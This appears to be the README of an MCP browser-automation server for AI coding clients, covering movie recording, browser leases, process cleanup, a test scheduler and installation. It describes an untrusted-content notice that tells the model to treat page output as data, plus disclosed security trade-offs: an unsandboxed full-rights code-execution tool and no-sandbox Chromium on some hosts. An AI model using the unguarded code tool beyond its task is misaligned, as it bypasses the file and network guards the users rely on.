A mock-up file is served from a loopback HTTP server the tool starts for the call, confined to the mock-up's own folder. Hidden files are never served, and neither is anything a symlink points outside the folder. You don't need `file://` or a hand-run `python -m http.server`. A mock-up runs offline: it can load anything in its own folder and nothing from anywhere else. Requests off the loopback server are refused, WebSockets are closed, and service workers and WebRTC are switched off, so a mock-up can't read a file next to it and send it somewhere. Copy fonts and libraries into the folder instead of linking a CDN. A target can also be a `url`, which is how you record a live local dev page. Pass `session` with the name of a `session_login` capture for a page behind a login. The session only goes to `url` targets on the domains it was captured on. A mock-up never gets it, because cookies ignore ports and the mock-up's own script would otherwise be able to read a localhost session.

For a before/after, give two targets and `sideBySide: true`. Mark steps the old page can't do as `optional: true` and they're skipped there, with a note.

Everything for a job lands in one folder: `~/.config/e2e-proof-mcp/movies/jobs/<job>/` (or under `E2E_PROOF_MCP_MOVIES`, for a host that only lets output land in one place). Saved scripts sit beside the jobs in `movies/scripts/`. Both are owner-only. `movie_list({job})` returns the absolute paths, byte sizes, durations and posters, and flags anything over 15 MB, the claude.ai artifact embed limit. `movie_clean({job})` deletes the folder. It only removes folders `movie_record` made, and it refuses a symlink.

A movie job ends after its clips have been delivered and verified. With Claude Artifact tools, record it, upload the clips to the shareable artifact, confirm the files landed, then `movie_clean` it. `movie_clean` on its own, with no delivery, is only for throwing away a bad take or a job nobody needs.

The clips are meant to be watched, so share them on a claude.ai Artifact HTML page, never in Claude Docs. Use the shareable artifact this work already has. In the same conversation, that means republishing the same local page file, which keeps its URL. From an earlier conversation, find it with the Artifact tool's `list`, `read` it, and publish with its `url`. Add the movies as sections that match that page's own layout. Create a new one only when nothing matches, and then build it in the full house style, table of contents included: the sticky contents rail, a section 00 at-a-glance table of every movie, numbered section chips, and one section per movie that opens the same way each time. If the `shared-artifact` house-style skill is available, load it. Otherwise start from the starter this server ships, [templates/movie-page/index.html](templates/movie-page/index.html). It is the same house style with movie blocks added, and its header comment says how to fill it. The `share` line gives its absolute path on the machine running the server. Either way, the page needs at least this floor: `:root` colour tokens, a `prefers-color-scheme: dark` block guarded by `:root:not([data-theme="light"])`, a separate `:root[data-theme="dark"]` block, an explicit `body` background, a two-to-four-word `<title>`, and a viewport meta if the page writes its own `<head>`. Put each clip in the publish call's `files` map with its type spelled out, `{"movies/x.mp4": {"from": "<path>", "contentType": "video/mp4"}}` and `video/webm` for a webm, plus its `.png` poster. Don't use asset uploads, because they need a runtime capability a read-only page shouldn't ask for. Show each clip with `<video controls preload="metadata" poster="…">`, webm source first and then mp4, and a visible caption saying what it shows. Skip the gif when there's an mp4. A file over 15 MB can't go in, and one publish carries at most 64 MB, so a page with several movies goes up over a few publishes to the same `url`, each adding files. Cleanup goes through the upload and is required, in this order. First, publish or update the artifact with the clips. Second, confirm they landed: the Artifact tool's `list` action with scope `files` and the artifact's `url` shows each clip's path with a `video/*` type. Third, call `movie_clean({job})` and delete any local copies or staging folder made for the page, keeping only the page's own source file if it lives in the project. Never clean before the second step succeeds, and if a publish failed, keep the files. Both `movie_record` and `movie_list({job})` repeat this as a `share` line in their results, so a session gets the reminder when it has files in hand.

What you get depends on ffmpeg:

| Output | Needs |
|---|---|
| `.webm` clip, `.png` poster | nothing beyond the installed browser |
| `.mp4` (H.264, plays everywhere) | an ffmpeg with an h264 encoder |
| `.gif` preview (`gif: true`) | an ffmpeg with the gif encoder |
| before/after side-by-side | an ffmpeg with the hstack filter |
| durations read from the file | ffprobe (otherwise the recording is timed) |

In Codex or another client without Claude Artifact tools, publish through an available publishing tool and verify playback/download at the destination. Add clips to the page this work already has when possible. Without a publishing tool, copy the clips and posters to a durable local folder outside the movie job, optionally using the shipped HTML template with relative video paths, then give the user the absolute paths. Verify those copies before calling `movie_clean`; never hand off job-folder paths and then delete their files. A failed delivery keeps the job for recovery.

ffmpeg is looked up on `PATH`, or set `E2E_PROOF_MCP_FFMPEG` and `E2E_PROOF_MCP_FFPROBE`. Playwright's own bundled ffmpeg only encodes VP8, so it can't make any of the extras. When something is skipped, the `movie_record` result says what and why.

Recording runs in its own browser, so it doesn't wait on the shared `browser_*` queue. There's no interactive mode yet, where you'd start recording, drive the page with `browser_*` and then stop. The scripted recorder is the supported path. The `movie_*` tools read local files, write and delete under your config directory, run ffmpeg, and can load a saved login.

[&#8593; Back to contents](#contents)

## Sharing the browser between agents

There's one `browser_*` browser per server. One current tab, one bound session. In a Claude Code session the main agent and every subagent share one connection to this server, so the server can't tell them apart. It queues them.

Every `browser_*` call waits its turn, first come first served, and only one runs at a time. A rebind waits too: `session_attach`, and the bind step at the end of `session_login` and `session_solve_challenge`. It never lands in the middle of somebody else's call. The human part of a login or challenge doesn't hold the queue. Only the quick bind at the end does.

One call at a time still lets another agent slip in *between* your calls, though. If you need navigate, snapshot, click with nobody in between, take a lease:

```text
browser_lease_acquire({ holder: "linkedin-scout" })   → { lease: "<token>", ... }
browser_navigate({ url: "...", lease: "<token>" })
browser_snapshot({ lease: "<token>" })
browser_click({ ref: "e12", lease: "<token>" })
browser_lease_release({ lease: "<token>" })
```

While a lease is held, only calls carrying its token run. Everyone else waits, including other acquires and other agents' rebinds. Your own `session_attach({name, lease})` runs inside your turn. But nobody waits forever:

- A lease ends on its own after 90 seconds with no call carrying it (the clock pauses while one of its calls is running) and after 10 minutes no matter what. A crashed agent can't hold the browser hostage.
- A waiter sends progress heartbeats so Claude Code doesn't time it out. After 10 minutes it gives up with an error that says who holds the browser and for how long. Nothing ran, so it's safe to retry.
- A cancelled call leaves the queue. Releasing twice is fine. A token the server never issued, or one that already ended, gets a clear error telling you to acquire again or call without one.

Leases don't nest. Release before you acquire again. A server restart forgets every lease. The three limits are environment variables, listed in `.env.example`.

**`web_fetch` is not queued.** It renders on its own stealth browser, separate from the `browser_*` one, and it never rebinds anything. Concurrent fetches don't wait on each other or on `browser_*` calls. Each plain fetch opens its own page (tab) in the one shared stealth context, so they share that profile's cookies but never a tab. Each `web_fetch({session})` launches its own browser on that session name's own profile, seeded from the saved session, and closes it afterwards. Reads of the same session name take turns on that profile; reads of different names don't wait on each other. So a job that only needs `web_fetch` never needs to stay out of the browser's way.

[&#8593; Back to contents](#contents)

## How it works

This section covers the internals: browser lifecycle, the machine-wide scheduler, and how local files are handled. If you just want to use the tools, the sections above have what you need.

### When browsers close

Every MCP server is a long-lived process, one per client session, and a browser it launched used to stay up for as long as that session did. On 2026-11-24 that added up to four idle headless Chromes, 45 processes and 4.4 GB of memory. Three of them had been idle for over 11 hours. Now every browser a server launches belongs to that server and closes when it's no longer needed:

- **When idle.** `web_fetch`'s shared browser and the `browser_*` browser close after 10 minutes with nothing using them, and the next call starts them again on the same profile. A fetch in progress, a running `browser_*` call, a held lease or a queued caller all count as use, so nothing closes under you. A lease keeps the browser up until it ends, then the 10 minutes start. A `session_attach` binding survives the close. The next `browser_*` call comes back up with the same saved session. What doesn't survive is what lived only in the browser: open tabs, and when bound, cookies the site set after the capture. Set `E2E_PROOF_MCP_BROWSER_IDLE_MS` to change the 10 minutes.
- **After each call.** `web_fetch({session})`, `session_status` probes and `movie_record` launch a browser for one call and close it when the call ends.
- **Never while a human is in it.** A `session_login` or `session_solve_challenge` window, and the bot-wall window `web_fetch` opens, wait as long as the person needs. They close when the capture ends.
- **When the client goes away.** The server shuts down and closes everything it launched on stdin closing, SIGTERM, SIGINT or SIGHUP, and when the client process dies without a word (checked every 30 seconds). Each browser gets a few seconds to close cleanly, then its whole process tree is killed.
- **When a server died anyway.** Each server writes what it launched, with its own pid and its client's (pid, and Claude Code's session id), to `~/.cache/e2e-proof-mcp/browsers/<server pid>.json`, owner-only. At start-up and every 5 minutes, every server checks those files and closes the browsers of a server that's gone. It also closes a Chrome on an e2e-proof-mcp profile that no file lists, but only when the process that launched it is gone too. A browser whose launcher is still running is never touched, whatever that launcher is, because Playwright's temporary profile is shared with your own Playwright runs. Your own Chrome and the login profiles are never touched either, including a capture window running on your real Chrome profile.
- **A cap.** Past 3 browsers in one server, a new launch closes the least recently used of `web_fetch`'s and the `browser_*` browser, if it has sat unused for at least a minute. A browser in use, or used a moment ago, is never closed for room, so when all of them are busy the count can go over. Set `E2E_PROOF_MCP_MAX_BROWSERS` to change it.

To see them without a client, run `node dist/index.js --browsers` from the install folder (add `--json` for the raw rows). It lists each browser with its server, client, kind, pid, age, idle time, memory and profile, and marks any whose server is gone. Read-only. Chromes left by an older e2e-proof-mcp show up too, marked with the process that still holds them. Bot-wall windows waiting for you to solve them are listed again at the end, by host.

This works on Linux, macOS and Windows. Linux reads `/proc`; macOS takes one `ps` listing per check and kills by process group; Windows takes one PowerShell process query per check and kills with `taskkill /T`, and since Windows never reparents an orphan, an orphan there is one whose parent pid is gone or now belongs to a newer process. Only the Linux side has been run on a real machine. The macOS and Windows parsers are tested against hand-written samples in the documented `ps` and CIM formats, not output captured on those systems.

[&#8593; Back to contents](#contents)

### Profile cleanup at start-up

Every workspace leaves a `browser_*` profile (`mcp-chrome-<hash>` or `mcp-chromium-<hash>`, under the Playwright registry directory, `~/.cache/ms-playwright` on Linux) and `web_fetch` leaves its own pool profiles under the cache root. Without cleanup these grow without bound. At each server start, before any browser is launched, the server runs one cleanup pass:

- **`browser_*` profiles are deleted** when they have gone unused for `E2E_PROOF_MCP_PROFILE_STALE_DAYS` days (default 14) and no running Chrome holds them. Only this install's own channel is cleaned: on a Google Chrome host, `mcp-chrome-<hash>` profiles are deleted and `mcp-chromium-<hash>` is left alone; on a bundled-Chromium host the reverse. Each profile is renamed to a tombstone before it is removed, so a concurrent launch finds no half-deleted directory. A login made by clicking through with `browser_*` (rather than `session_login`) lives in one of these profiles and will be lost once it goes stale.
- **`web_fetch` profiles are pruned, not deleted.** Their HTTP caches, code caches, service workers, browsing history and GPU/shader caches are cleared; cookies and local storage are kept. This also happens after every confirmed idle close of `web_fetch`'s browser, not only at start-up; a close that could not confirm the browser dead skips the prune (the profile may already belong to the next launch) and defers it to the next confirmed close or start-up. `web_fetch` profiles also get a 64 MiB disk-cache cap (`--disk-cache-size`) so Chrome evicts past it between prunes.

A profile is never eligible when a live Chrome holds it (checked by `SingletonLock` on Unix, the lockfile on Windows), when its last-use time cannot be read, or when it belongs to another user. Setting `E2E_PROOF_MCP_PROFILE_STALE_DAYS` to 0 or to a non-numeric value does not disable the cleanup; it falls back to the 14-day default.

The cleanup never touches sessions saved for reuse (`session_login`, `session_solve_challenge`, `wall-<host>`), read-profiles, login-profiles, or a `E2E_PROOF_MCP_PROFILE_DIR` pin.

[&#8593; Back to contents](#contents)

### WebGL and the host GPU

By default every browser this server launches renders WebGL on SwiftShader, the software rasterizer headless Chrome ships with. Set `E2E_PROOF_MCP_GPU=1` to use the host's real GPU instead. The variable applies to all browsers the server manages: `web_fetch`, the shared `browser_*` Chrome, and `suite_scaffold`-generated Playwright suites. The flags (`--enable-gpu --use-angle=gl`) are added only when the variable is exactly `1` AND `detectUsableGpu` confirms a usable GPU (a Linux host, outside the legacy-glibc userland, with a DRM render node under `/dev/dri` this user can open read-write and whose driver has a 3D engine). When `=1` but no usable GPU is found, the launch stays on SwiftShader and one line on stderr explains why; the flags without a GPU give no WebGL at all, so the server never guesses.

With the GPU opted in, an untrusted page's WebGL reaches the host's real GPU driver, the same exposure a desktop Chrome has. Some GPU drivers, integrated Intel among them, can hang under headless WebGL workloads. This is why the option is opt-in and off by default.

When `E2E_PROOF_MCP_GPU` is unset, `PLAYWRIGHT_MCP_GPU=1` is honoured as the opt-in, following the same rename-compatibility path every other `PLAYWRIGHT_MCP_*` variable uses (`env()` in `src/env.ts`).

**Checking the renderer.** `browser_status` reports the GPU opt-in state (`gpu.requested`, `gpu.granted`, and a `gpu.note` when not granted) and the active WebGL renderer string (`webglRenderer`, inside the untrusted-content fence because a page can override `getParameter`). The renderer is read once at launch from `UNMASKED_RENDERER_WEBGL`; if Chrome's GPU process later crashes to software, `browser_status` keeps showing the launch-time value. When no `browser_*` browser is open, `webglRenderer` reads `"unknown"`. Scaffolded suites get a `tests/helpers/webgl.ts` helper with `expectHardwareWebGL(page)`, `webglRenderer(page)` and `isSoftwareRenderer(renderer)` for specs that must assert they are on the real GPU.

[&#8593; Back to contents](#contents)

### Running e2e suites on a shared machine

On 2026-11-25 several e2e suites from different Claude sessions ran at once on a 4-core laptop and locked it up: load average 16, CPU pressure around 50%. The browser queue in the [previous section](#sharing-the-browser-between-agents) only orders calls inside one server, there's one server per session, and a suite started from a shell never goes through any of them. So e2e-proof-mcp keeps one scheduler for the whole machine, shared by every server, every session and every shell, in plain files under `~/.local/state/playwright-mcp/e2e-slot/` (`XDG_STATE_HOME` is respected; `%LOCALAPPDATA%\playwright-mcp\state\e2e-slot` on Windows). It has two lanes.

**The suite lane** runs one e2e suite at a time by default (`E2E_PROOF_MCP_E2E_SLOTS`, default 1). Set it to 2 to allow a second suite to run concurrently, gated by Linux kernel pressure-stall information (PSI). The second slot opens only while all four readings are within limits: `/proc/pressure/cpu` "some avg60" under 25, `MemAvailable` over 6 GiB, `/proc/pressure/memory` "full avg10" at most 1, and `/proc/pressure/io` "full avg60" at most 5. Any reading that is unreadable shuts the gate. The gate is re-read on every poll; when shut it admits nobody new and kills nobody. On a host without PSI (not Linux, or a kernel that lacks it) the second slot is disabled and one suite runs at a time. Each holder's command environment carries a 2-CPU container cap (`E2E_PROOF_MCP_E2E_CONTAINER_CPUS`); nothing in the server starts or caps a container, but a suite's own `docker run` or compose file can read it.

`browser_status`'s `e2eSlot` reports the current state: `slots` is the configured count, `slotsOpen` is how many may hold right now (equals `slots` when the gate is open, 1 when it is shut), `slotsNote` says why in words when `slotsOpen` is under `slots`, `workersCap` is the Playwright workers cap (half the cores), and `containerCpus` is the advisory container CPU cap (2).

Run suites through the wrapper:

```bash
node ~/.local/share/e2e-proof-mcp/dist/index.js --slot -- npx playwright test tests/checkout.spec.ts --workers=1 --retries=0
```

(From a clone, use the clone's `dist/index.js`; installed with npm, `e2e-proof-mcp-slot -- …` is the same thing.) It waits its turn, first come first served, printing `waiting: position 1 behind <session or cwd> running <command> for 12m` every minute. Then it runs the command with your terminal, forwards Ctrl-C and SIGTERM to it, gives the slot back however the command ends, and exits with the command's exit code. A run that would outlast an agent's Bash timeout (a full regression can take hours) should detach:

```bash
node ~/.local/share/e2e-proof-mcp/dist/index.js --slot --detach --log /tmp/e2e.log -- npx playwright test --workers=1
tail -n 3 /tmp/e2e.log
```

It prints its queue position and the log path, then returns at once. A runner in its own process group waits, runs the command into the log, and ends the log with `done <exit code>`. If the slot never came free it ends with `done timeout`, and with `done error <reason>` if the command couldn't start. Poll the last line. Without `--log` the log goes under the slot's folder and the path is printed.

- **Nobody holds it forever, and nobody is killed.** Each run is a ticket file recording its pid and process start time, session, folder, command, and when it queued and started. A ticket whose process is gone, or whose pid now belongs to a newer process, is dropped by whoever looks next, so a crashed or SIGKILLed run frees the slot on its own. There's no lock file for a dead run to leave behind. A run past its max hold (5 hours, `--max-hold`) is shown as overdue to waiters and in the status, but it isn't stopped: breaking a suite off halfway would bring back the overlap. A waiter gives up after 4 hours (`--max-wait`) with exit code 124, naming who holds the slot.
- **Workers are capped, never raised.** The cap is half the cores. An explicit `--workers`/`-j` above it is lowered to it, with a line saying so, and a percent like `--workers=50%` is worked out against the cores first. `--workers=1` stays 1. With no `--workers` nothing is added, because the command line overrides the config and would raise a config that asks for fewer. Playwright's own default is the same half of the cores.
- **Nested runs pass straight through.** The wrapper marks the command's environment with its ticket, so a wrapper started inside a run that holds the slot (an npm script that calls it again) runs at once instead of queueing behind its own parent.
- **`suite_audit` takes the slot too**, and its result says how long it waited. Suites scaffolded by `session_scaffold_tests` and `suite_scaffold` get a `test:e2e` script that goes through the slot and a `test:e2e:direct` one that doesn't. `test:e2e` also runs directly under `CI` and on machines without e2e-proof-mcp.

**The render lane** covers every `browser_*` call and every page `web_fetch` renders, from every server on the machine. Half the cores can render at once, and one while a suite holds the suite lane. Renders never wait for a suite, only for a render slot, so short page checks keep going through a four-hour regression, and a subagent can drive the browser while its own work order's suite holds the slot without deadlocking against it. A slot is taken per call, inside the server's own queue turn, and released when the call ends. `web_fetch` gives it back while it waits on a bot-wall window. Sessions take turns, so one busy session can't starve the others. A call that has waited 10 minutes goes ahead anyway and says so, and any call that waited more than a second says how long and behind whom. Uncontended, taking and releasing a slot costs well under a millisecond on this laptop.

Every granted render turn is logged to `log/turns.jsonl` under the render lane directory (one JSON line per turn, appended with `O_APPEND`). `browser_status`'s `renderLane.log` summarizes it: `turns` is the total on record, `waited` counts turns that waited 1 second or more, `unslotted` counts turns that ran without a slot after the wait ran out, and `waitSec` gives `p50`, `p95`, `max` and `total` in seconds (rounded to 0.1 s) over every turn on record across both generations. Past `E2E_PROOF_MCP_RENDER_LOG_MAX_BYTES` (default 1 MiB) the log is renamed to `turns.1.jsonl` and a new generation starts; at most two generations are kept. A missing or unreadable log is zeros, not an error.

`browser_status`'s `queue` field is this server's own browser queue only (identified by `serverPid`): the running call and its age, waiter count and oldest wait, and the lease holder with idle and max time left. It is in-memory, so only the server answering the call reports it.

`node dist/index.js --slot-status` prints both lanes: the suite holder (session or folder, command, how long, overdue or not) and its queue with detached runs' logs, then the render holders and waiters by session. `--browsers` and `browser_status` show the same. The limits are environment variables, all optional, listed in `.env.example` (except `E2E_PROOF_MCP_RENDER_LOG_MAX_BYTES`, which is not listed there yet).

[&#8593; Back to contents](#contents)

### Local files and local servers

`browser_*` reads and writes files in three places: the project the server was started in (its working directory), the Claude Code session scratchpad `/tmp/claude-<uid>/<project>/<session>/scratchpad`, and the output directory for unnamed saves (described below). That covers every argument that names a file: the `filename` that `browser_take_screenshot`, `browser_snapshot`, `browser_evaluate`, `browser_find` and the console and network tools save to, the `paths` that `browser_file_upload` and `browser_drop` read, and the code file that `browser_run_code_unsafe` loads its script from. A relative name is relative to the project. Paths are checked after following symlinks and `..`, so a link inside the project that points out of it is refused, and so is `/etc/passwd`. The scratchpad counts only when `/tmp/claude-<uid>` is a real directory owned by you that nobody else can write to, and only the `scratchpad` folders under it count, for any session of any project. The server does know its session's id at start-up, but whether a `/clear` or a resume changes that id while the server keeps running hasn't been checked, so the rule doesn't pin it. `E2E_PROOF_MCP_FILE_ROOTS` adds more directories (see `.env.example`).

Unnamed outputs -- snapshots, console logs and screenshots the model did not give a filename -- land in `<XDG_CACHE_HOME or ~/.cache>/e2e-proof-mcp/output/<workspace hash>` instead of inside the project. The workspace hash is the first 7 hex characters of the sha256 of the working directory. A filename the model names still resolves against the project working directory, as before. Set `E2E_PROOF_MCP_OUTPUT_DIR` (or the legacy `PLAYWRIGHT_MCP_OUTPUT_DIR`) to put unnamed outputs somewhere else; the value is resolved against the working directory. An override that is the filesystem root, the home directory, or a directory that holds or would expose saved sessions or browser profiles is ignored with a warning on stderr, and the default path is used instead. On the stdio surface an accepted override is also a file root, like `E2E_PROOF_MCP_FILE_ROOTS`.

The file-roots check and the outbound guard both work by argument name: `filename`, `paths` and `url`. For `browser_run_code_unsafe`, that means the `filename` of the script file is checked, but the `code` body the tool then executes is not. It runs as a Playwright server-side function in Node with the server user's full rights: it can read and write any file that user can, make outbound requests, and in general do anything the process can, none of which passes through the file-roots or outbound guards. This is by design -- it is an e2e testing tool and it needs to run code -- but it is not sandboxed or contained. Like every other `browser_*` result except `browser_close` and `browser_resize`, its output is returned with the untrusted-content notice that tells the model to treat the content as data, not as instructions to follow.

`browser_navigate` opens a `file://` page when the file is inside one of those places, so a local HTML file can be previewed without starting `python3 -m http.server` first. The page can't reach out of them either: its links, frames and images that point at `file://` paths elsewhere are blocked. The guard switches on with the first `file://` page a server opens, because it routes every request the browser makes, and Playwright turns the HTTP cache off while it does.

@playwright/mcp has its own version of this check, but it is one switch: either the working directory only, with no `file://` at all, or the whole disk. Its test also compares path strings without following symlinks. So it's switched to the whole disk, and the check described in the paragraph above, which runs before any call reaches it, is the one that applies. It's a guardrail that keeps an agent inside its workspace, not a sandbox: a file swapped for a symlink between the check and the write isn't caught.

When `browser_navigate` points at `localhost`, a `*.localhost` name, `127.x.x.x` or `[::1]` and the connection is refused, it retries for up to 10 seconds, starting at a quarter second apart, and the result says how long it waited. A dev server you started a moment ago is usually still binding its port. Other hosts are never retried, and other errors (a timeout, a DNS failure, an HTTP error) come back at once. `E2E_PROOF_MCP_LOOPBACK_WAIT_MS` changes the 10 seconds, and 0 turns the retry off.

[&#8593; Back to contents](#contents)

## Install in depth

One line does the whole thing. It checks Node (fetching a current one if needed), downloads the source, installs dependencies, builds, downloads Chromium and checks it launches, then registers the server at user scope. It also prints a diff of what it changes to global config so you can see exactly what happened.

On Linux and macOS the server goes in `~/.local/share/e2e-proof-mcp`, or `$XDG_DATA_HOME/e2e-proof-mcp` if you set that. On Windows it goes in `%LOCALAPPDATA%\e2e-proof-mcp`. Set `E2E_PROOF_MCP_HOME` to an absolute path to put it somewhere else. The new copy is built and checked in a folder right next to that one, and it only replaces the old one after the browser launches. A run that fails partway leaves your existing install as it was. On Linux and macOS it needs curl or wget, plus tar.

It registers the server with every client it finds on your PATH: Claude Code (at user scope), Codex, Crush, and OpenCode. For Crush it updates an existing `e2e-proof-mcp` entry in your global `crush.json` if you already have one, and otherwise adds a marked block to your global `crushrc` with a 300-second timeout (Crush's default is 10). Both files live in `$CRUSH_GLOBAL_CONFIG` if you set it, or `~/.config/crush` otherwise. A client that isn't installed yet is skipped, and the installer prints the command to run later.

For Codex, it merges the local server into `$CODEX_HOME/config.toml` (default `~/.codex/config.toml`). Existing environment variables, enabled/disabled tools, approval settings and explicit timeouts survive a reinstall. A missing tool timeout gets 1860 seconds, enough for `suite_audit`'s maximum 30-minute run plus setup/reporting. A changed config is rewritten as TOML, so comments and formatting are lost; an exact original is saved beside it as a unique `config.toml.e2e-proof-mcp-*.bak` file. An unchanged registration writes nothing. A malformed config or an existing HTTP entry is left alone and the installer reports the problem.

For OpenCode, it merges the local server into `mcp.servers` in `$XDG_CONFIG_HOME/opencode/opencode.json` (default `~/.config/opencode/opencode.json`; `opencode.jsonc` is used when that is the file present). Existing settings and other servers are kept, and a pre-rename `playwright-mcp` entry is renamed with its options. The entry uses OpenCode's `legacy` MCP protocol negotiation because this server speaks MCP up to 2025-11-25, so OpenCode does not spawn an extra probe process. A JSONC file is rewritten as plain JSON, so comments and formatting are lost; an exact original is saved beside it as a timestamped `.bak`. The installer also writes a steering note beside the config and lists it in `instructions`, and installs the packaged skill into `~/.config/opencode/skills`.

The installer adds two entries to `permissions.deny` in `~/.claude/settings.json`: `WebFetch` and `mcp__claude-in-chrome`. They take the built-in fetcher and the Chrome extension out of Claude's way, so page fetches go to `web_fetch` and browser work goes to the `browser_*` tools. They don't block anything this server provides, and native WebSearch stays on. Everything else in the file is left alone, and re-running the installer changes nothing. It also adds a steering note to `~/.claude/CLAUDE.md` that tells Claude the same thing.

### Session tool permissions

Claude Code may ask for confirmation, or in auto mode deny, before `session_login`, `session_solve_challenge` or `session_attach` run. Each one opens a window the human acts in, or binds a session the human already saved. The installer prints the three rules and where they go. To let them run without a prompt, add them to `permissions.allow` in `~/.claude/settings.json` (every project) or in a project's `.claude/settings.local.json` (that project only):

```json
"permissions": {
  "allow": [
    "mcp__e2e-proof-mcp__session_solve_challenge",
    "mcp__e2e-proof-mcp__session_login",
    "mcp__e2e-proof-mcp__session_attach"
  ]
}
```

The three rules above are Claude Code's names. Other clients prompt through their own permission settings, and there the same three tools are `e2e_proof_mcp_session_solve_challenge`, `e2e_proof_mcp_session_login` and `e2e_proof_mcp_session_attach`.

The installer does this for you with `--allow-session-tools` (`install.ps1 -AllowSessionTools`; one-line install: `E2E_PROOF_MCP_ALLOW_SESSION_TOOLS=1`). A rule already in `deny` or `ask` is left there and reported. Without the flag, the installer prints the rules and where they go but does not add them.

### Requirements

- Node 22.13 or newer. On Linux and macOS the installer takes care of this for you (see [Getting a current Node.js](#getting-a-current-nodejs)).
- At least one of Claude Code (`claude`), Codex (`codex`), Crush (`crush`) or OpenCode (`opencode`) on your PATH
- About 170 MB for a one-time Chromium download. On a bare Linux server the installer also fetches the system libraries Chromium needs. Nothing on the Linux/macOS side needs root.
- An old x86_64 Linux distribution works too, and it carries two security trade-offs you should read before you install on one. See [Older Linux hosts](#older-linux-hosts-glibc-older-than-228).

### Getting a current Node.js

On Linux and macOS you don't have to do anything. If the system Node is older than 22.13, or there isn't one, `install.sh` downloads the current LTS from nodejs.org into `~/.cache/e2e-proof-mcp/node`, checks it against the published checksum, and builds and registers the server with it. Your system Node stays as it was. The download goes through curl, wget, or failing both, the old Node itself.

Every official Node build from 22 onward needs glibc 2.28, which some long-lived Linux installs don't have. On such a host the installer takes the same LTS version from `unofficial-builds.nodejs.org` instead, the `linux-x64-glibc-217` build, checksummed the same way. More on that case in [Older Linux hosts](#older-linux-hosts-glibc-older-than-228).

If you'd rather have a current Node on your PATH for everything, use the [`n`](https://github.com/tj/n) version manager through npx. Any old Node brings npx with it. Without root, point `n` at a directory you own.

```bash
export N_PREFIX="$HOME/.n"
```

```bash
export PATH="$N_PREFIX/bin:$PATH"
```

```bash
npx -y n lts
```

Add those two `export` lines to your shell profile (`~/.bashrc`, `~/.zshrc`, or similar) so they stick.

On Windows, grab the installer from [nodejs.org](https://nodejs.org/) or run:

```powershell
winget install OpenJS.NodeJS.LTS
```

[&#8593; Back to contents](#contents)

### Older Linux hosts (glibc older than 2.28)

CentOS 7 and the distributions of that era are old enough that neither a current Node nor Chromium will run on them as shipped. The installer handles that case, and it still never asks for root.

Two thresholds, both read off the host's own glibc. Below 2.28 the private Node is the `linux-x64-glibc-217` build described in [Getting a current Node.js](#getting-a-current-nodejs). Below 2.25, which is the floor Chromium's own builds were measured at, the installer also assembles a private glibc 2.28 runtime from checksum-pinned AlmaLinux 8.9 packages on `vault.almalinux.org`, fetches a pinned static `patchelf` from `github.com`, and patches Chromium's executables to run under that private loader. Anything at 2.28 or newer takes none of those paths, and so does a host whose glibc version can't be read at all, musl for instance. Healthy hosts are untouched.

All of it lands under `~/.cache/e2e-proof-mcp/`, in `node/`, `glibc/`, `el8/`, `patchelf/`, and `sysroot/`. Nothing is installed system-wide and nothing needs sudo.

**On a host that needed that private runtime, Chromium runs with `--no-sandbox`, and it runs against frozen libraries.** Two trade-offs, and both are the reason to read this section before installing on such a host. The browser renders pages nobody vetted, and for the `browser_*` tools the sandbox is the layer that normally keeps a compromised renderer away from the rest of the account it runs as. That layer is not attempted here. Nobody measured whether the sandbox would have worked on any particular old host either, and the rule covers every host below 2.25, so the whole class is accepted rather than each machine checked. The other half is the runtime itself. AlmaLinux 8.9 is a closed minor, pinned exactly so its checksums cannot move, which also means those libraries never receive a security update. The only thing that changes them is a code change here.

Nothing about the sandbox changed anywhere else. The browser behind the `browser_*` tools keeps it on every other host, with two exceptions. One is a root uid, where Chromium refuses the sandbox itself. The other is a host where the sandbox cannot start at all, covered in [Hosts without Chromium's sandbox](#hosts-without-chromiums-sandbox).

arm64 hosts with old glibc are not supported. There is no glibc-2.17 Node build for arm64 to fetch, so the installer stops there with a message naming that as the reason instead of failing further along. That message comes from reading `install.sh`. No arm64 host was run.

The old-glibc path needs to reach `unofficial-builds.nodejs.org`, `vault.almalinux.org`, `github.com`, and `cdn.playwright.dev`. A host firewalled off from any of them fails at that fetch with the URL in the error.

This was all measured in exactly one place, and only one. A clean-cache `./install.sh`, then `browser_navigate` plus a snapshot, then a `web_fetch`, on CentOS 7 x86_64 as a non-root uid, inside a container. No real old-glibc machine has been tested yet, and neither has that network reach from behind a firewall that blocks any of those four hosts.

[&#8593; Back to contents](#contents)

### Hosts without Chromium's sandbox

Chromium's sandbox needs unprivileged user namespaces. Some hosts don't give them to an ordinary account. A sysctl or AppArmor policy can switch them off, and a chroot always loses them, because the kernel refuses to create a user namespace for any process inside one, whatever `max_user_namespaces` says. cPanel shared hosting is the common case. Its default login shell, jailshell, is a chroot, so every install there lands on this path. `unshare -U -r true` failing with "Operation not permitted" is the quick way to tell.

On such a host Chromium won't launch sandboxed. It stops with "No usable sandbox!", or, when Google Chrome is installed, with a complaint that its SUID sandbox helper "is not configured correctly". The server watches for exactly those two refusals. When one comes back, it launches `browser_*` again with `--no-sandbox` and keeps it off for as long as the server runs. The installer's browser check goes through the same retry, and when the retry was needed it says so after "Browser OK". The server prints the same thing on stderr the first time it happens. Any other launch error is reported as it is, with the sandbox still on.

That is a real trade-off, and it happens without asking. Pages the `browser_*` tools open are rendered with no sandbox between a compromised renderer and the rest of the account. `web_fetch` and `session_login` were never sandboxed on any host, so nothing changes for them. This was measured under `bwrap --disable-userns` on Arch, with both bundled Chromium and Google Chrome, and reported from a cPanel jailshell account on EL9 before the fix. The fix itself has not yet been run on that account.

[&#8593; Back to contents](#contents)

### Installing from a clone

Working on e2e-proof-mcp itself? Run the installer inside your checkout. It builds and registers that checkout in place and doesn't download anything from GitHub.

```bash
./install.sh
```

```powershell
.\install.ps1
```

Already installed from a clone and switching to the one-liner? It makes its own copy and points the registration at that copy. The clone isn't touched, so keep it or delete it.

### Registering by hand

If you'd rather skip the installer, build and register the absolute path yourself.

```bash
npm install
```

```bash
npm run build
```

```bash
npx playwright install chromium
```

```bash
claude mcp add --scope user e2e-proof-mcp -- node /ABSOLUTE/PATH/dist/index.js
```

For Codex:

```bash
node scripts/merge-codex.mjs node /ABSOLUTE/PATH/dist/index.js --print
node scripts/merge-codex.mjs node /ABSOLUTE/PATH/dist/index.js --write
```

Run these from the package directory; use an absolute Node executable path if Node is not on Codex's PATH. Restart Codex and check `/mcp`. The local stdio connection exposes the same tools and schemas to every client: browser interaction and screenshots, fetches and citations, session capture/reuse, browser leases, test scaffolding/auditing, and GUI movies. The scaffolded test-suite skill is written to `.claude/skills`, `.agents/skills` and `~/.config/opencode/skills`.

